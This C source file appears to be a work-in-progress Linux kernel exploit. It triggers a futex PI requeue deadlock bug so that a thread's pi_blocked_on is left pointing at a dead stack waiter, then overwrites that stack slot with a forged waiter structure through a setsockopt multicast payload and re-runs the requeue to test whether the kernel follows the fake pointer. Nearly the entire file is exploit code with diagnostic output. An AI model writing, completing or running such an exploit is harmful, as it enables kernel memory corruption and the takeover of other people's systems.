/* Correct model test: the thread that owns the dangling pi_blocked_on must be
 * the thread that runs the stamping syscall.
 *
 * The waiter lives on thread T's kernel stack.  After the -EDEADLK rollback the
 * bug leaves T->pi_blocked_on pointing at that (now unreachable) stack slot.
 * T then returns from futex() and calls setsockopt(); the copy_from_user() of
 * the MCAST payload lands on the SAME stack at the SAME depth, i.e. exactly
 * where the dead rt_waiter sits.  A second thread then re-triggers the walk,
 * which follows T->pi_blocked_on into our payload.
 *
 * Stamping from a different thread (my earlier attempt) writes to that other
 * thread's stack and can never reach T's waiter -- which is why it produced no
 * evidence either way.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <pthread.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>
#include <fcntl.h>

#include "stamp.h"

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target, *spare;
static volatile int g_T_ready, g_T_stamped, g_T_done;
static volatile int g_T_tid;

static void on_sigusr1(int sig) { (void)sig; }
static int g_stamp_fd;
static unsigned g_prio_off;

/* Thread T: takes part in the deadlock, then does its own stamping. */
static void *thread_T(void *p)
{
    (void)p;
    g_T_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_T_ready = 1;

    long r = futex6(park, FUTEX_WAIT_REQUEUE_PI, 0, NULL, target, 0);
    printf("[st] T futex returned %ld errno=%d  (pi_blocked_on now stale)\n",
           r, errno);

    /* Same thread, same stack: this is the write that lands on the dead
     * rt_waiter. */
    uint8_t payload[CAR_MCAST_LEN_SAFE];
    struct fake_waiter fw = { .lock = (uint64_t)(uintptr_t)spare,
                              .task = 0, .prio = 0, .deadline = 0 };
    stamp_build(payload, &fw, g_prio_off);
    int sf = stamp_fire(g_stamp_fd, payload);
    printf("[st] T stamped rc=%d errno=%d\n", sf, errno);
    g_T_stamped = 1;

    while (!g_T_done)
        sched_yield();
    return NULL;
}

/* Owner: blocks on target, then on inner -> closes the cycle. */
static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(30000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2; spare = inner + 3;
    *spare = 0;

    g_stamp_fd = stamp_open();
    if (g_stamp_fd < 0) { printf("[st] no socket\n"); return 1; }
    g_prio_off = CAR_MCAST_PRIO_OFF;
    if (argc > 1) g_prio_off = (unsigned)strtoul(argv[1], NULL, 0);
    printf("[st] prio_off=%#x\n", g_prio_off);

    /* A no-op *handler* (not SIG_IGN) is required: futex_wait_queue_me() sleeps
     * in schedule() and only an actually-delivered signal sets TIF_SIGPENDING
     * and wakes it.  SIG_IGN would leave the task parked forever. */
    struct sigaction sa = {0};
    sa.sa_handler = on_sigusr1;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGUSR1, &sa, NULL);

    pthread_t T, o;
    pthread_create(&T, NULL, thread_T, NULL);
    while (!g_T_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    errno = 0;
    long base = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[st] deadlock requeue=%ld errno=%d\n", base, errno);

    /* T's futex did not return on its own: the -EDEADLK rollback leaves the
     * task parked but no longer in any lock's waiter tree, so nothing will ever
     * wake it.  That is exactly the GhostLock state, and it is why the stamping
     * has to be done BY that thread.  Force it back into userspace with a
     * signal: the futex wait is interruptible, and -EINTR unwinds it without
     * touching the stale pi_blocked_on. */
    printf("[st] T still parked (expected); sending SIGUSR1 to unblock it\n");
    int pk = pthread_kill(T, SIGUSR1);
    printf("[st] pthread_kill rc=%d (%s) T tid=%d\n", pk, strerror(pk), g_T_tid);
    /* also check the disposition we installed */
    struct sigaction sa_chk;
    sigaction(SIGUSR1, NULL, &sa_chk);
    printf("[st] SIGUSR1 handler=%p flags=%#x\n",
           (void *)sa_chk.sa_handler, (unsigned)sa_chk.sa_flags);
    for (int i = 0; i < 200 && !g_T_stamped; i++)
        usleep(1000);
    if (!g_T_stamped) {
        printf("[st] T did not resume; dumping kernel-visible state\n");
        /* Where is T actually parked?  /proc/<tid>/wchan and /stack tell us
         * which kernel function never returned. */
        char path[64];
        snprintf(path, sizeof path, "/proc/%d/wchan", g_T_tid);
        int wf = open(path, O_RDONLY);
        if (wf >= 0) {
            char b[128] = {0};
            if (read(wf, b, sizeof b - 1) > 0)
                printf("[st] T wchan = %s\n", b);
            close(wf);
        }
        snprintf(path, sizeof path, "/proc/%d/status", g_T_tid);
        int sf2 = open(path, O_RDONLY);
        if (sf2 >= 0) {
            char b[4096];
            ssize_t n = read(sf2, b, sizeof b - 1);
            if (n > 0) {
                b[n] = 0;
                char *ln = strtok(b, "\n");
                while (ln) {
                    if (!strncmp(ln, "State:", 6) || !strncmp(ln, "SigQ", 4) ||
                        !strncmp(ln, "SigPnd", 6) || !strncmp(ln, "ShdPnd", 6))
                        printf("[st] %s\n", ln);
                    ln = strtok(NULL, "\n");
                }
            }
            close(sf2);
        }
        return 0;
    }

    /* Second walk: it now follows T->pi_blocked_on into the stamped slot. */
    errno = 0;
    long after = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[st] post-stamp requeue=%ld errno=%d\n", after, errno);
    printf("[st] VERDICT: %s\n",
           (after != -1 && errno != 35) ? "STAMP LANDED" : "no landing evidence");

    g_T_done = 1;
    printf("[st] survived\n");
    return 0;
}
